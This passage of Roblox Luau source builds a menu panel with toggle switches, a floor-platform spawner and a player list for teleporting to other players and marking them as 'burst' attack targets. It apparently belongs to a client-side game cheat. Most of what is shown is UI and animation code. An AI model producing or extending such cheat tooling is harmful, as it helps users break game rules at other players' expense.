		TweenService:Create(ringMid, tInfo, { BackgroundColor3 = C_AT_CORE_ON, BackgroundTransparency = 0.35 }):Play()
		TweenService:Create(ringCore, tInfo, { BackgroundColor3 = C_AT_CORE_ON, BackgroundTransparency = 0.05 }):Play()
	else
		TweenService:Create(burstBtn, tInfo, { BackgroundColor3 = C_AT_BG, BackgroundTransparency = 0.28 }):Play()
		TweenService:Create(ringOuter, tInfo, { BackgroundColor3 = C_AT_RING_OUTER, BackgroundTransparency = 0.78 }):Play()
		TweenService:Create(ringMid, tInfo, { BackgroundColor3 = C_AT_RING_MID, BackgroundTransparency = 0.55 }):Play()
		TweenService:Create(ringCore, tInfo, { BackgroundColor3 = C_AT_CORE_OFF, BackgroundTransparency = 0.12 }):Play()
	end
	syncBurstOuterBorder()
end

local menuScroll = Instance.new("ScrollingFrame")
menuScroll.Name = "MenuScroll"
menuScroll.Size = UDim2.new(1, -10, 1, -14)
menuScroll.Position = UDim2.fromOffset(5, 7)
menuScroll.BackgroundTransparency = 1
menuScroll.BorderSizePixel = 0
menuScroll.ScrollBarThickness = 3
menuScroll.CanvasSize = UDim2.fromOffset(0, 306)
menuScroll.ZIndex = 201
menuScroll.Parent = menuPanel

local function createIosSwitchRow(yOffset, offText, onText, initialOn, onChanged)
	local row = Instance.new("Frame")
	row.Size = UDim2.new(1, -8, 0, 46)
	row.Position = UDim2.fromOffset(4, yOffset)
	row.BackgroundColor3 = Color3.fromRGB(30, 30, 33)
	row.BackgroundTransparency = 0.08
	row.BorderSizePixel = 0
	row.ZIndex = 201
	row.Parent = menuScroll
	Instance.new("UICorner", row).CornerRadius = UDim.new(0, 10)

	local lbl = Instance.new("TextLabel")
	lbl.Size = UDim2.new(1, -68, 1, 0)
	lbl.Position = UDim2.fromOffset(9, 0)
	lbl.BackgroundTransparency = 1
	lbl.RichText = true
	lbl.Text = initialOn and ("<b>" .. onText .. "</b>") or offText
	lbl.TextColor3 = initialOn and Color3.fromRGB(64, 212, 102) or Color3.fromRGB(165, 165, 174)
	lbl.Font = Enum.Font.Gotham
	lbl.TextSize = math.floor(12 * 0.8 + 0.5)
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.ZIndex = 202
	lbl.Parent = row

	local pill = Instance.new("TextButton")
	pill.Size = UDim2.fromOffset(50, 26)
	pill.Position = UDim2.new(1, -57, 0.5, -13)
	pill.BackgroundColor3 = initialOn and Color3.fromRGB(52, 199, 89) or Color3.fromRGB(115, 115, 122)
	pill.BackgroundTransparency = 0
	pill.BorderSizePixel = 0
	pill.Text = ""
	pill.AutoButtonColor = false
	pill.ZIndex = 202
	pill:SetAttribute("IsSwitchPill", true)
	pill:SetAttribute("SwitchState", initialOn == true)
	pill.Parent = row
	Instance.new("UICorner", pill).CornerRadius = UDim.new(1, 0)

	local glow = Instance.new("Frame")
	glow.Name = "GreenGlow"
	glow.Size = UDim2.fromOffset(34, 34)
	glow.AnchorPoint = Vector2.new(0.5, 0.5)
	glow.Position = UDim2.fromScale(0.5, 0.5)
	glow.BackgroundColor3 = Color3.fromRGB(52, 199, 89)
	glow.BackgroundTransparency = 1
	glow.BorderSizePixel = 0
	glow.ZIndex = 202
	glow.Parent = pill
	Instance.new("UICorner", glow).CornerRadius = UDim.new(1, 0)

	local knob = Instance.new("Frame")
	knob.Size = UDim2.fromOffset(22, 22)
	knob.Position = UDim2.fromOffset(2, 2)
	knob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	knob.BackgroundTransparency = 0
	knob.BorderSizePixel = 0
	knob.ZIndex = 203
	knob.Parent = pill
	Instance.new("UICorner", knob).CornerRadius = UDim.new(1, 0)

	local state = initialOn
	local switchTweenInfo = TweenInfo.new(0.22, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
	local textFadeSeq = 0
	local glowSeq = 0

	local function renderSwitch(instant)
		glowSeq += 1
		local gSeq = glowSeq
		pill:SetAttribute("SwitchState", state == true)
		local targetColor = state and Color3.fromRGB(52, 199, 89) or Color3.fromRGB(115, 115, 122)
		local targetKnobPos = state and UDim2.fromOffset(26, 2) or UDim2.fromOffset(2, 2)
		local targetGlowPos = state and UDim2.fromOffset(37, 13) or UDim2.fromOffset(13, 13)
		local plainNext = state and onText or offText
		local nextText = state and ("<b>" .. plainNext .. "</b>") or plainNext
		local targetTextColor = state and Color3.fromRGB(64, 212, 102) or Color3.fromRGB(165, 165, 174)
		if instant then
			lbl.Text = nextText
			lbl.TextTransparency = 0
			pill.BackgroundColor3 = targetColor
			pill.BackgroundTransparency = 0
			knob.Position = targetKnobPos
			knob.BackgroundTransparency = 0
			glow.Position = targetGlowPos
			glow.BackgroundTransparency = 1
			glow:SetAttribute("TargetGlowTrans", 1)
			lbl.TextColor3 = targetTextColor
		else
			TweenService:Create(pill, switchTweenInfo, { BackgroundColor3 = targetColor, BackgroundTransparency = 0 }):Play()
			TweenService:Create(knob, switchTweenInfo, { Position = targetKnobPos, BackgroundTransparency = 0 }):Play()
			TweenService:Create(lbl, switchTweenInfo, { TextColor3 = targetTextColor }):Play()
			if state then
				glow.Position = UDim2.fromOffset(26, 13)
				glow.Size = UDim2.fromOffset(32, 32)
				glow.BackgroundTransparency = 0.35
				glow:SetAttribute("TargetGlowTrans", 1)
				local pulseOut = TweenService:Create(glow, TweenInfo.new(0.45, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
					Size = UDim2.fromOffset(48, 48),
					Position = targetGlowPos,
					BackgroundTransparency = 1,
				})
				pulseOut:Play()
				pulseOut.Completed:Connect(function()
					if glowSeq ~= gSeq or isDestroyed then return end
					glow.Size = UDim2.fromOffset(34, 34)
					glow.BackgroundTransparency = 1
					glow:SetAttribute("TargetGlowTrans", 1)
				end)
			else
				glow:SetAttribute("TargetGlowTrans", 1)
				TweenService:Create(glow, TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
					Position = targetGlowPos,
					BackgroundTransparency = 1,
				}):Play()
			end
			if lbl.Text ~= nextText then
				textFadeSeq += 1
				local seq = textFadeSeq
				local outTween = TweenService:Create(lbl, TweenInfo.new(0.11, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), { TextTransparency = 1 })
				outTween:Play()
				outTween.Completed:Connect(function()
					if textFadeSeq ~= seq or isDestroyed then return end
					lbl.Text = nextText
					TweenService:Create(lbl, TweenInfo.new(0.14, Enum.EasingStyle.Quad, Enum.EasingDirection.In), { TextTransparency = 0 }):Play()
				end)
			end
		end
	end
	renderSwitch(true)

	pill.MouseButton1Click:Connect(function()
		state = not state
		renderSwitch(false)
		if onChanged then onChanged(state) end
	end)

	return row, function(v) state = v; renderSwitch(false) end
end

createIosSwitchRow(10, "Default Mode", "FPS Mode", attackSpeedMode == "FPS", function(isFps)
	attackSpeedMode = isFps and "FPS" or "DEFAULT"
	fpsAccumulator = 0
	syncBurstOuterBorder()
end)

createIosSwitchRow(60, "Exclude Friends", "Include Friends", includeFriends, function(enabled)
	includeFriends = enabled
end)

createIosSwitchRow(110, "Default Spawn", "Floor Spawn", extraToggleState, function(enabled)
	extraToggleState = enabled
end)

createIosSwitchRow(160, "Soft Glow", "Full Glow", glowBoostEnabled, function(enabled)
	glowBoostEnabled = enabled
	updateGlowAndShadow()
end)

-- 5th menu switch toggle: FOV beta
createIosSwitchRow(210, "FOV beta", "FOV beta", fovBetaEnabled, function(enabled)
	setFovBetaEnabled(enabled)
end)

-- 6th menu item: Air Platform Y (< 0) input + Spawn button
local function ensureAirPlatformPart()
	if isDestroyed then return nil end
	if airPlatformPart and airPlatformPart.Parent then
		return airPlatformPart
	end
	local ok, p = pcall(function()
		local part = Instance.new("Part")
		part.Name = "BU3_2_AirPlatform"
		part.Size = Vector3.new(CUSTOM_FLOOR_SPAN, CUSTOM_FLOOR_THICKNESS, CUSTOM_FLOOR_SPAN)
		part.Anchored = true
		part.CanCollide = true
		part.CanTouch = false
		part.CanQuery = false
		part.Color = Color3.fromRGB(255, 214, 10)
		part.Transparency = 0.95
		part.Material = Enum.Material.Neon
		part.Parent = Workspace
		return part
	end)
	if ok and p then
		airPlatformPart = p
		return p
	end
	return nil
end

local function syncAirPlatform(yVal, refPos)
	if isDestroyed or not airPlatformEnabled then return end
	local targetY = (type(yVal) == "number" and yVal == yVal and yVal < 0) and yVal or -124
	airPlatformY = targetY
	CUSTOM_FLOOR_Y = targetY
	local px, pz = 0, 0
	if refPos then
		px, pz = refPos.X, refPos.Z
	end
	local p = ensureAirPlatformPart()
	if p then
		pcall(function()
			p.Size = Vector3.new(CUSTOM_FLOOR_SPAN, CUSTOM_FLOOR_THICKNESS, CUSTOM_FLOOR_SPAN)
			p.Position = Vector3.new(0, targetY - (CUSTOM_FLOOR_THICKNESS * 0.5), 0)
			p.Anchored = true
			p.CanCollide = true
			p.CanTouch = false
			p.CanQuery = false
			p.Color = Color3.fromRGB(255, 214, 10)
			p.Transparency = 0.95
			p.Material = Enum.Material.Neon

			local oldBill = p:FindFirstChild("VoidFloorTag")
			if oldBill then oldBill:Destroy() end

			local stampGui = p:FindFirstChild("EngravedCoordGui")
			if not stampGui then
				stampGui = Instance.new("SurfaceGui")
				stampGui.Name = "EngravedCoordGui"
				stampGui.Face = Enum.NormalId.Top
				stampGui.SizingMode = Enum.SurfaceGuiSizingMode.PixelsPerStud
				stampGui.PixelsPerStud = 20
				stampGui.AlwaysOnTop = false
				stampGui.LightInfluence = 0.6
				stampGui.Parent = p

				local numLbl = Instance.new("TextLabel")
				numLbl.Name = "CoordNumber"
				numLbl.Size = UDim2.fromOffset(180, 90)
				numLbl.AnchorPoint = Vector2.new(0.5, 0.5)
				numLbl.BackgroundTransparency = 1
				numLbl.TextColor3 = Color3.fromRGB(120, 12, 8)
				numLbl.TextTransparency = 0.25
				numLbl.Font = Enum.Font.GothamBlack
				numLbl.TextScaled = true
				numLbl.TextStrokeTransparency = 0.85
				numLbl.TextStrokeColor3 = Color3.fromRGB(255, 190, 185)
				numLbl.Parent = stampGui
			end

			local numLbl = stampGui:FindFirstChild("CoordNumber")
			if numLbl and numLbl:IsA("TextLabel") then
				local halfSpan = CUSTOM_FLOOR_SPAN * 0.5
				local u = math.clamp((px + halfSpan) / CUSTOM_FLOOR_SPAN, 0.02, 0.98)
				local v = math.clamp((pz + halfSpan) / CUSTOM_FLOOR_SPAN, 0.02, 0.98)
				numLbl.Position = UDim2.fromScale(u, v)
				numLbl.Text = string.format("%.0f", targetY)
			end
		end)
	end
end

local function spawnCustomFloorAtY(yVal)
	if isDestroyed then return false end
	if type(yVal) ~= "number" or yVal ~= yVal or yVal >= 0 then
		return false
	end
	CUSTOM_FLOOR_Y = yVal
	airPlatformY = yVal
	airPlatformEnabled = true
	local r = root or (player.Character and player.Character:FindFirstChild("HumanoidRootPart"))
	syncAirPlatform(yVal, r and r.Position or nil)
	if customFloorPart and customFloorPart.Parent then
		pcall(function()
			customFloorPart:Destroy()
		end)
		customFloorPart = nil
	end
	return true
end

local floorRow, yBox, floorSpawnBtn
do
	floorRow = Instance.new("Frame")
	floorRow.Name = "FloorRow6"
	floorRow.Size = UDim2.new(1, -8, 0, 46)
	floorRow.Position = UDim2.fromOffset(4, 260)
	floorRow.BackgroundColor3 = Color3.fromRGB(30, 30, 33)
	floorRow.BackgroundTransparency = 1
	floorRow.BorderSizePixel = 0
	floorRow.ZIndex = 201
	floorRow.Parent = menuScroll
	Instance.new("UICorner", floorRow).CornerRadius = UDim.new(0, 10)

	yBox = Instance.new("TextBox")
	yBox.Name = "FloorYInput"
	yBox.Size = UDim2.new(1, -76, 1, -12)
	yBox.Position = UDim2.fromOffset(8, 6)
	yBox.BackgroundColor3 = Color3.fromRGB(20, 20, 22)
	yBox.BackgroundTransparency = 1
	yBox.BorderSizePixel = 0
	yBox.Text = "-124"
	yBox.PlaceholderText = "Y (< 0)"
	yBox.PlaceholderColor3 = Color3.fromRGB(145, 145, 155)
	yBox.TextColor3 = Color3.fromRGB(235, 235, 242)
	yBox.Font = Enum.Font.GothamMedium
	yBox.TextSize = 11
	yBox.ClearTextOnFocus = false
	yBox.ZIndex = 202
	yBox.Parent = floorRow
	Instance.new("UICorner", yBox).CornerRadius = UDim.new(0, 8)

	floorSpawnBtn = Instance.new("TextButton")
	floorSpawnBtn.Name = "FloorSpawnBtn"
	floorSpawnBtn.Size = UDim2.fromOffset(58, 34)
	floorSpawnBtn.Position = UDim2.new(1, -64, 0.5, -17)
	floorSpawnBtn.BackgroundColor3 = Color3.fromRGB(52, 199, 89)
	floorSpawnBtn.BorderSizePixel = 0
	floorSpawnBtn.Text = "Floor"
	floorSpawnBtn.TextColor3 = Color3.fromRGB(20, 20, 22)
	floorSpawnBtn.Font = Enum.Font.GothamBold
	floorSpawnBtn.TextSize = 10
	floorSpawnBtn.AutoButtonColor = false
	floorSpawnBtn.ZIndex = 202
	floorSpawnBtn.Parent = floorRow
	Instance.new("UICorner", floorSpawnBtn).CornerRadius = UDim.new(0, 8)

	local function trySpawnFloor()
		local raw = tostring(yBox.Text or ""):gsub("%s+", "")
		local num = tonumber(raw)
		if num and num < 0 then
			if spawnCustomFloorAtY(num) then
				floorSpawnBtn.BackgroundColor3 = Color3.fromRGB(52, 199, 89)
				floorSpawnBtn.TextColor3 = Color3.fromRGB(20, 20, 22)
			end
		else
			floorSpawnBtn.BackgroundColor3 = Color3.fromRGB(160, 40, 35)
			floorSpawnBtn.TextColor3 = Color3.fromRGB(242, 242, 247)
			task.delay(0.8, function()
				if not isDestroyed and floorSpawnBtn and floorSpawnBtn.Parent then
					floorSpawnBtn.BackgroundColor3 = Color3.fromRGB(52, 199, 89)
					floorSpawnBtn.TextColor3 = Color3.fromRGB(20, 20, 22)
				end
			end)
		end
	end

	floorSpawnBtn.MouseButton1Click:Connect(trySpawnFloor)
	yBox.FocusLost:Connect(function(enterPressed)
		if enterPressed then
			trySpawnFloor()
		end
	end)

	spawnCustomFloorAtY(-124)
end

local menuAnimSeq = 0
local menuPanelTargetBgTrans = 0.20
local menuPanelTargetStrokeTrans = 0.22
local menuActiveTweens = {}

local function cancelMenuTweens()
	for _, tw in ipairs(menuActiveTweens) do
		pcall(function() tw:Cancel() end)
	end
	table.clear(menuActiveTweens)
end

local function playMenuTween(inst, info, props)
	local tw = TweenService:Create(inst, info, props)
	table.insert(menuActiveTweens, tw)
	tw:Play()
	return tw
end

local function setMenuPanelVisibleAnimated(open)
	menuBtn.Text = open and "-" or "+"
	menuAnimSeq += 1
	local seq = menuAnimSeq
	cancelMenuTweens()
	local panelTween = TweenInfo.new(0.2, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)

	local function collectTargets()
		local frames, strokes, texts, buttons = {}, {}, {}, {}
		for _, d in ipairs(menuPanel:GetDescendants()) do
			if d:IsA("UIStroke") then
				table.insert(strokes, d)
			elseif d:IsA("TextLabel") or d:IsA("TextBox") then
				table.insert(texts, d)
			elseif d:IsA("TextButton") then
				table.insert(buttons, d)
			elseif d:IsA("Frame") then
				table.insert(frames, d)
			end
		end
		return frames, strokes, texts, buttons
	end

	if open then
		local BOTH_GAP = 12
		local halfOffset = math.floor((MENU_PANEL_SIZE + BOTH_GAP) * 0.5 + 0.5)
		local slideInfo = TweenInfo.new(0.24, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
		menuPanel.AnchorPoint = Vector2.new(0.5, 0.5)
		tpPanel.AnchorPoint = Vector2.new(0.5, 0.5)
		menuPanel.Visible = true
		menuDismissBackdrop.Visible = true
		if tpPanel.Visible then
			menuPanel.Position = UDim2.new(0.5, -halfOffset, 0.5, 0)
			playMenuTween(tpPanel, slideInfo, { Position = UDim2.new(0.5, halfOffset, 0.5, 0) })
		else
			menuPanel.Position = UDim2.fromScale(0.5, 0.5)
		end
		menuPanel.BackgroundTransparency = 1
		menuStroke.Transparency = 1
		local frames, strokes, texts, buttons = collectTargets()
		for _, f in ipairs(frames) do f.BackgroundTransparency = 1 end
		for _, s in ipairs(strokes) do s.Transparency = 1 end
		for _, t in ipairs(texts) do t.TextTransparency = 1 end
		for _, b in ipairs(buttons) do
			b.TextTransparency = 1
			if b:GetAttribute("IsSwitchPill") then b.BackgroundTransparency = 1 end
		end

		playMenuTween(menuPanel, panelTween, { BackgroundTransparency = menuPanelTargetBgTrans })
		playMenuTween(menuStroke, panelTween, { Transparency = menuPanelTargetStrokeTrans })
		for _, f in ipairs(frames) do
			if f == floorRow then
				f.BackgroundTransparency = 1
			elseif f.Name == "GreenGlow" then
				playMenuTween(f, panelTween, { BackgroundTransparency = 1 })
			elseif f.Parent and f.Parent:IsA("TextButton") then
				playMenuTween(f, panelTween, { BackgroundTransparency = 0 })
			else
				playMenuTween(f, panelTween, { BackgroundTransparency = 0.08 })
			end
		end
		for _, s in ipairs(strokes) do
			playMenuTween(s, panelTween, { Transparency = 0.22 })
		end
		for _, t in ipairs(texts) do
			if t == yBox then
				t.BackgroundTransparency = 1
				playMenuTween(t, panelTween, { TextTransparency = 0 })
			elseif t:IsA("TextBox") then
				playMenuTween(t, panelTween, { BackgroundTransparency = 0.15, TextTransparency = 0 })
			else
				playMenuTween(t, panelTween, { TextTransparency = 0 })
			end
		end
		for _, b in ipairs(buttons) do
			if b:GetAttribute("IsSwitchPill") then
				local isOn = b:GetAttribute("SwitchState") == true
				local targetBg = isOn and Color3.fromRGB(52, 199, 89) or Color3.fromRGB(115, 115, 122)
				b.BackgroundColor3 = targetBg
				playMenuTween(b, panelTween, { BackgroundTransparency = 0, TextTransparency = 0 })
			else
				playMenuTween(b, panelTween, { BackgroundTransparency = 0, TextTransparency = 0 })
			end
		end
	else
		if not menuPanel.Visible then
			if not tpPanel.Visible then menuDismissBackdrop.Visible = false end
			return
		end
		if not tpPanel.Visible then menuDismissBackdrop.Visible = false end
		local frames, strokes, texts, buttons = collectTargets()
		local outTween = playMenuTween(menuPanel, panelTween, { BackgroundTransparency = 1 })
		playMenuTween(menuStroke, panelTween, { Transparency = 1 })
		for _, f in ipairs(frames) do playMenuTween(f, panelTween, { BackgroundTransparency = 1 }) end
		for _, s in ipairs(strokes) do playMenuTween(s, panelTween, { Transparency = 1 }) end
		for _, t in ipairs(texts) do playMenuTween(t, panelTween, { TextTransparency = 1 }) end
		for _, b in ipairs(buttons) do playMenuTween(b, panelTween, { BackgroundTransparency = 1, TextTransparency = 1 }) end
		outTween.Completed:Connect(function()
			if menuAnimSeq ~= seq or isDestroyed then return end
			menuPanel.Visible = false
			if yBox then
				yBox.Visible = true
				yBox.BackgroundTransparency = 1
				yBox.TextTransparency = 1
			end
			if tpPanel.Visible then
				TweenService:Create(tpPanel, TweenInfo.new(0.24, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
					Position = UDim2.fromScale(0.5, 0.5),
				}):Play()
			else
				syncMenuBtnAndClamp()
			end
		end)
	end
end

local isFriendPlayer
local getTargetPartForPlayer
local getMyReferencePos
local teleportCharacterToFriend
local setTpPanelVisible

local function canTpAllPlayers()
	return true
end

local function executeTpToFriend(targetUserId)
	local targetFriend = Players:GetPlayerByUserId(targetUserId)
	if not targetFriend then return end
	local fRoot = getTargetPartForPlayer(targetFriend)
	local myPos = getMyReferencePos()
	local dist = (myPos and fRoot) and (myPos - fRoot.Position).Magnitude or 0

	if dist > TP_DETECT_RANGE or dist >= TP_RESPAWN_DISTANCE or not fRoot then
		pendingFriendTp = {
			userId = targetFriend.UserId,
			name = targetFriend.Name,
			attemptsLeft = 1,
			expiresAt = os.clock() + 20,
		}
		tpBusy = true
		task.spawn(function()
			pcall(function()
				local c = player.Character or char
				local h = c and c:FindFirstChildOfClass("Humanoid") or hum
				if h then
					h:ChangeState(Enum.HumanoidStateType.Dead)
					h.Health = 0
				end
				if c then c:BreakJoints() end
			end)
			local deadline = os.clock() + 14
			while not isDestroyed and pendingFriendTp and os.clock() < deadline do
				task.wait(0.1)
			end
			pendingFriendTp = nil
			tpBusy = false
		end)
		return
	end
	teleportCharacterToFriend(targetFriend, player.Character or char, root)
end

local function isSpecialHighlightUser(op)
	if not op then return false end
	return string.lower(tostring(op.Name or "")) == string.lower(SPECIAL_GLOW_USERNAME)
end

local function refreshFriendTpList()
	for _, ch in ipairs(tpListScroll:GetChildren()) do
		if ch:IsA("Frame") or ch:IsA("TextLabel") then
			ch:Destroy()
		end
	end

	syncTpPlayerCache()
	local isSpecial = canTpAllPlayers()
	local query = ""
	if isSpecial then
		query = string.lower(string.match(tpSearchBox.Text or "", "^%s*(.-)%s*$") or "")
	end

	local function matchesSearch(op)
		if not isSpecial or query == "" then return true end
		local n = string.lower(tostring(op.Name or ""))
		local d = string.lower(tostring(op.DisplayName or ""))
		return string.find(n, query, 1, true) ~= nil or string.find(d, query, 1, true) ~= nil
	end

	local tier0, tier1, tier2 = {}, {}, {}
	for _, op in ipairs(Players:GetPlayers()) do
		if op ~= player then
			if isSpecialHighlightUser(op) then
				if matchesSearch(op) then table.insert(tier0, op) end
			elseif isFriendPlayer(op) then
				if matchesSearch(op) then table.insert(tier1, op) end
			elseif isSpecial then
				if matchesSearch(op) then table.insert(tier2, op) end
			end
		end
	end

	local targets = {}
	for _, op in ipairs(tier0) do table.insert(targets, { player = op, isSpecialTop = true, isFriend = isFriendPlayer(op) }) end
	for _, op in ipairs(tier1) do table.insert(targets, { player = op, isSpecialTop = false, isFriend = true }) end
	for _, op in ipairs(tier2) do table.insert(targets, { player = op, isSpecialTop = false, isFriend = false }) end

	if #targets == 0 then
		local emptyLbl = Instance.new("TextLabel")
		emptyLbl.Size = UDim2.new(1, 0, 0, 46)
		emptyLbl.BackgroundColor3 = Color3.fromRGB(30, 30, 33)
		emptyLbl.BackgroundTransparency = 0.08
		emptyLbl.BorderSizePixel = 0
		emptyLbl.Text = "None"
		emptyLbl.TextColor3 = Color3.fromRGB(165, 165, 174)
		emptyLbl.Font = Enum.Font.Gotham
		emptyLbl.TextSize = 11
		emptyLbl.ZIndex = 222
		emptyLbl.Parent = tpListScroll
		Instance.new("UICorner", emptyLbl).CornerRadius = UDim.new(0, 10)
		tpListScroll.CanvasSize = UDim2.fromOffset(0, 46)
		return
	end

	local ROW_H = 23
	local ROW_GAP = 5
	for idx, entry in ipairs(targets) do
		local op = entry.player
		local row = Instance.new("Frame")
		row.LayoutOrder = idx
		row.Size = UDim2.new(1, 0, 0, ROW_H)
		row.BackgroundColor3 = Color3.fromRGB(30, 30, 33)
		row.BackgroundTransparency = 0.34
		row.BorderSizePixel = 0
		row.ZIndex = 222
		row.Parent = tpListScroll
		Instance.new("UICorner", row).CornerRadius = UDim.new(1, 0)

		local nameLbl = Instance.new("TextLabel")
		nameLbl.Name = "PlayerNameLabel"
		nameLbl.Size = UDim2.new(1, -44, 1, 0)
		nameLbl.Position = UDim2.fromOffset(10, 0)
		nameLbl.BackgroundTransparency = 1
		nameLbl.Text = op.DisplayName
		if entry.isSpecialTop then
			nameLbl.TextColor3 = Color3.fromRGB(255, 214, 10)
		elseif entry.isFriend then
			nameLbl.TextColor3 = Color3.fromRGB(64, 212, 102)
		else
			nameLbl.TextColor3 = Color3.fromRGB(242, 242, 247)
		end
		nameLbl.Font = Enum.Font.GothamMedium
		nameLbl.TextSize = 10
		nameLbl.TextXAlignment = Enum.TextXAlignment.Left
		nameLbl.TextTruncate = Enum.TextTruncate.AtEnd
		nameLbl.ZIndex = 226
		nameLbl.Parent = row

		local targetUserId = op.UserId
		local targetKey = tostring(targetUserId)
		local isChecked = (customBurstTargets[targetKey] == true)

		local rowClickBtn = Instance.new("TextButton")
		rowClickBtn.Name = "RowDoubleClickArea"
		rowClickBtn.Size = UDim2.new(1, -34, 1, 0)
		rowClickBtn.Position = UDim2.fromOffset(0, 0)
		rowClickBtn.BackgroundTransparency = 1
		rowClickBtn.BorderSizePixel = 0
		rowClickBtn.Text = ""
		rowClickBtn.AutoButtonColor = false
		rowClickBtn.ZIndex = 224
		rowClickBtn.Parent = row

		local lastRowTapClock = 0
		local lastRowActionClock = 0
		local TP_DOUBLE_TAP_WINDOW = 0.35
		local function onRowTapped()
			local now = os.clock()
			if (now - lastRowActionClock) < 0.08 then
				return
			end
			if lastRowTapClock > 0 and (now - lastRowTapClock) <= TP_DOUBLE_TAP_WINDOW then
				lastRowTapClock = 0
				lastRowActionClock = now
				tpBusy = false
				setTpPanelVisible(false)
				task.defer(function()
					if not isDestroyed then
						executeTpToFriend(targetUserId)
					end
				end)
			else
				lastRowTapClock = now
			end
		end
		rowClickBtn.MouseButton1Click:Connect(onRowTapped)

		local checkBtn = Instance.new("TextButton")
		checkBtn.Name = "TargetCheckBox"
		checkBtn.Size = UDim2.fromOffset(16, 16)
		checkBtn.Position = UDim2.new(1, -22, 0.5, -8)
		checkBtn.BackgroundColor3 = isChecked and Color3.fromRGB(52, 199, 89) or Color3.fromRGB(48, 48, 52)
		checkBtn.BackgroundTransparency = isChecked and 0.12 or 0.35
		checkBtn.BorderSizePixel = 0
		checkBtn.Text = ""
		checkBtn.AutoButtonColor = false
		checkBtn.ZIndex = 227
		checkBtn.Parent = row
		Instance.new("UICorner", checkBtn).CornerRadius = UDim.new(1, 0)

		local checkStroke = Instance.new("UIStroke", checkBtn)
		checkStroke.Color = isChecked and Color3.fromRGB(52, 199, 89) or Color3.fromRGB(145, 145, 155)
		checkStroke.Thickness = 1.5
		checkStroke.Transparency = 0.15

		local checkToggleGuard = 0
		local function onCheckToggled()
			local now = os.clock()
			if (now - checkToggleGuard) < 0.08 then return end
			checkToggleGuard = now
			isChecked = not isChecked
			if isChecked then
				customBurstTargets[targetKey] = true
			else
				customBurstTargets[targetKey] = nil
			end
			checkBtn.BackgroundColor3 = isChecked and Color3.fromRGB(52, 199, 89) or Color3.fromRGB(48, 48, 52)
			checkBtn.BackgroundTransparency = isChecked and 0.12 or 0.35
			checkBtn.Text = ""
			checkStroke.Color = isChecked and Color3.fromRGB(52, 199, 89) or Color3.fromRGB(145, 145, 155)
		end
		checkBtn.MouseButton1Click:Connect(onCheckToggled)
		checkBtn.Activated:Connect(onCheckToggled)
	end
	tpListScroll.CanvasSize = UDim2.fromOffset(0, #targets * (ROW_H + ROW_GAP))
end

tpSearchBox:GetPropertyChangedSignal("Text"):Connect(function()
	if tpPanel.Visible and canTpAllPlayers() then
		pcall(refreshFriendTpList)
	end
end)

local lastTpListSyncClock = 0
local function requestTpListSync()
	if isDestroyed or not tpPanel.Visible then return end
	local now = os.clock()
	if (now - lastTpListSyncClock) < 0.12 then return end
	lastTpListSyncClock = now
	task.defer(function()
		if not isDestroyed and tpPanel.Visible then
			pcall(refreshFriendTpList)
		end
	end)
end

track(Players.PlayerAdded:Connect(function(op)
	if op and op ~= player then
		tpPlayerCache[tostring(op.UserId)] = {
			userId = op.UserId,
			name = op.Name,
			displayName = op.DisplayName,
			lastSeen = os.clock(),
		}
	end
	requestTpListSync()
end))
track(Players.PlayerRemoving:Connect(function(op)
	if op and op ~= player then
		tpPlayerCache[tostring(op.UserId)] = nil
	end
	requestTpListSync()
end))
syncTpPlayerCache()

local tpAnimSeq = 0

local function setTpPanelVisibleAnimated(open)
	tpAnimSeq += 1
	local seq = tpAnimSeq
	local panelTween = TweenInfo.new(0.2, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)

	local function collectTpTargets()
		local frames, labels, buttons, strokes = {}, {}, {}, {}
		for _, d in ipairs(tpPanel:GetDescendants()) do
			if d:IsA("UIStroke") then
				table.insert(strokes, d)
			elseif d:IsA("TextLabel") or d:IsA("TextBox") then
				table.insert(labels, d)
			elseif d:IsA("TextButton") then
				table.insert(buttons, d)
			elseif d:IsA("Frame") then
				table.insert(frames, d)
			end
		end
		return frames, labels, buttons, strokes
	end

	if open then
		local isSpecial = canTpAllPlayers()
		tpSearchBox.Visible = isSpecial
		if isSpecial then
			tpListScroll.Position = UDim2.fromOffset(7, 62)
			tpListScroll.Size = UDim2.new(1, -14, 1, -72)
		else
			tpListScroll.Position = UDim2.fromOffset(7, 10)
			tpListScroll.Size = UDim2.new(1, -14, 1, -20)
		end

		pcall(refreshFriendTpList)

		local BOTH_GAP = 12
		local halfOffset = math.floor((MENU_PANEL_SIZE + BOTH_GAP) * 0.5 + 0.5)
		local slideInfo = TweenInfo.new(0.24, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
		tpPanel.AnchorPoint = Vector2.new(0.5, 0.5)
		menuPanel.AnchorPoint = Vector2.new(0.5, 0.5)
		tpPanel.Visible = true
		tpPanel.ZIndex = 220
		tpListScroll.ZIndex = 221
		menuDismissBackdrop.ZIndex = 190
		menuDismissBackdrop.Visible = true
		if menuPanel.Visible then
			tpPanel.Position = UDim2.new(0.5, halfOffset, 0.5, 0)
			TweenService:Create(menuPanel, slideInfo, { Position = UDim2.new(0.5, -halfOffset, 0.5, 0) }):Play()
		else
			tpPanel.Position = UDim2.fromScale(0.5, 0.5)
		end
		tpPanel.BackgroundTransparency = 1
		tpStroke.Transparency = 1

		local frames, labels, buttons, strokes = collectTpTargets()
		for _, f in ipairs(frames) do f.BackgroundTransparency = 1 end
		for _, l in ipairs(labels) do l.TextTransparency = 1; if l == tpSearchBox then l.BackgroundTransparency = 1 end end
		for _, b in ipairs(buttons) do b.BackgroundTransparency = 1; b.TextTransparency = 1 end
		for _, s in ipairs(strokes) do s.Transparency = 1 end

		TweenService:Create(tpPanel, panelTween, { BackgroundTransparency = menuPanelTargetBgTrans }):Play()
		TweenService:Create(tpStroke, panelTween, { Transparency = menuPanelTargetStrokeTrans }):Play()
		for _, f in ipairs(frames) do
			local targetTrans = (f.Parent == tpListScroll) and 0.34 or 0.18
			TweenService:Create(f, panelTween, { BackgroundTransparency = targetTrans }):Play()
		end
		for _, l in ipairs(labels) do
			if l == tpSearchBox then
